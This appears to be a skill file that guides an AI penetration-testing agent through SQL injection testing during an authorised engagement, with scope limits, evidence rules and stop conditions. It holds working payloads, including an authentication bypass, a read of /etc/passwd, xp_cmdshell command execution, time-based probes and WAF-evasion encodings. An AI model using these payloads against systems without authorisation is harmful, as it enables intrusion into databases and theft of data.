---
name: web-sqli
description: "Invoke this skill when testing a web parameter, header, cookie, JSON field or path segment for SQL injection: error-, boolean-, time- and OOB-based confirmation, DBMS fingerprinting, UNION and stacked extraction, filter-aware evasion, and turning a confirmed injection into a replayable data-access finding."
phase: [vuln, exploit]
keywords: [sqli, sql injection, union, boolean, time-based, blind]

---

# SQL Injection

The exploitation counterpart of api-recon: that skill maps inputs, this one proves which of them reach a SQL parser and what a query can be made to return. A finding exists only when the injected request and the differing response are both captured; a scanner banner, an error page alone, or a payload that "should" work is not evidence.

**Tool fallback (check the runtime capability block first):** the mainline is `curl`/the HTTP custom tool plus manual payloads. `sqlmap` is optional acceleration, not a prerequisite — if it is absent, keep testing with the exact requests above; never cite scanner output you did not produce.

Attribution: condensed and rewritten from `SnailSploit/Claude-Red` `Skills/web/offensive-sqli` (MIT).

## Boundaries

- Extraction is read-only until the engagement says otherwise. One row, one schema name, or one version string proves the class; a full dump is out of scope and burns the target.
- Never run DROP, UPDATE, DELETE or stacked writers unless the record belongs to the test account you created.
- Time-based probes: a handful of repeats, never a loop. A timing test that degrades the service for other users is out of bounds.
- WAF-bypass testing stops when the bypass itself would require malformed traffic volume (see web-request-smuggling for desync, which is a different class).

## Checklist

### 1. Enumerate the real injection surface

- Query string, form body, JSON body, multipart parts, cookies, and headers that reach a query (`X-Forwarded-For`, `User-Agent`, `Referer`, `X-Request-Id`).
- Structural fields: `sort`, `order`, `orderby`, `column`, `limit`, `offset`, `filter[...]`, report builders and export endpoints.
- Second-order: a value stored now and interpolated into a query later (display name shown in an admin report, filename in a download query).
- Framework tells: `?sort=name` becoming `ORDER BY name`, or a GraphQL resolver passing an argument straight into a WHERE clause.

### 2. Confirm the class with the cheapest signal

- Error-based: send `'`, `"`, `\`, `') `, `1'` and compare the response body, status and timing against a control request.
- Boolean: `' AND 1=1-- -` versus `' AND 1=2-- -`; require the difference to reproduce three times before calling it.
- Time: `';SELECT pg_sleep(5)-- -` (PostgreSQL), `' OR SLEEP(5)-- -` (MySQL), `';WAITFOR DELAY '0:0:5'-- -` (MSSQL).
- OOB: force a DNS or HTTP callback to OAST_DOMAIN; the collaborator hit is the evidence when nothing changes in the response.
- Numeric context: `1 AND 1=1`, `1 AND 1=2`, `1-1`, `1*1` — no quotes needed.

### 3. Fingerprint the engine before exploiting

- Version: `@@version` (MySQL/MSSQL), `version()` (PostgreSQL), `v$version` (Oracle), `sqlite_version()` (SQLite).
- Concatenation: `'a'||'b'` (PG/Oracle/SQLite), `CONCAT('a','b')` (MySQL), `'a'+'b'` (MSSQL).
- Comment syntax that the parser accepts: `-- -`, `#`, `/* */`.
- Record the exact database error string: it identifies engine and often the query template, which the finding needs anyway.

### 4. Extract with the primitive that fits

- UNION: find the column count with `ORDER BY n`, then `UNION SELECT NULL,...`; place string columns to read `information_schema.tables`.
- Stacked queries: MSSQL and PostgreSQL when the driver allows multiple statements.
- Boolean-blind: binary search on `ASCII(SUBSTR(...))`, not a linear scan.
- Time-blind: same binary search with sleep/no-sleep; keep the delay above jitter and below the app timeout.
- File read only when it proves impact without touching user data (`LOAD_FILE('/etc/passwd')`, `pg_read_file`).

### 5. Evade filters when the simple payloads are eaten

- Case and comment mixing: `UnIoN/**/SeLeCt`, `/*!50000UNION*/` (MySQL versioned comments).
- Whitespace alternatives: `%09`, `%0a`, `+`, `/**/`.
- Keyword splitting: `UN/**/ION`, `SEL/**/ECT`.
- Encoding: double URL-encoding, overlong UTF-8, JSON \u escapes inside a body.
- When everything is blocked, stay on boolean or time inference and never send the token the WAF matches.

## Payload reference

| Goal | Payload |
|---|---|
| Auth bypass | `' OR '1'='1'-- -` |
| Column count | `ORDER BY 1-- -` until the error flips |
| UNION probe | `' UNION SELECT NULL,NULL-- -` |
| PG schema read | `' UNION SELECT table_name,NULL FROM information_schema.tables-- -` |
| MySQL file read | `' UNION SELECT LOAD_FILE('/etc/passwd'),NULL-- -` |
| MSSQL command | `';EXEC xp_cmdshell 'whoami'-- -` |
| PG delay | `';SELECT pg_sleep(5)-- -` |

## Evidence gate

- Exact request (method, path, headers, body), exact response, and the control response that differs.
- Blind classes need the repeatable timing delta or the OAST interaction record.
- The extracted value is quoted in the finding (version string, schema name, one row). "sqlmap says injectable" is not a finding.

## Stop conditions

- Injection confirmed but no extraction primitive and no OOB channel: record a negative-capability fact with the payloads tried; do not claim data access.
- WAF blocks every variant after three evasion rounds: record the rule signature and hand off to web-waf-bypass rather than grinding.
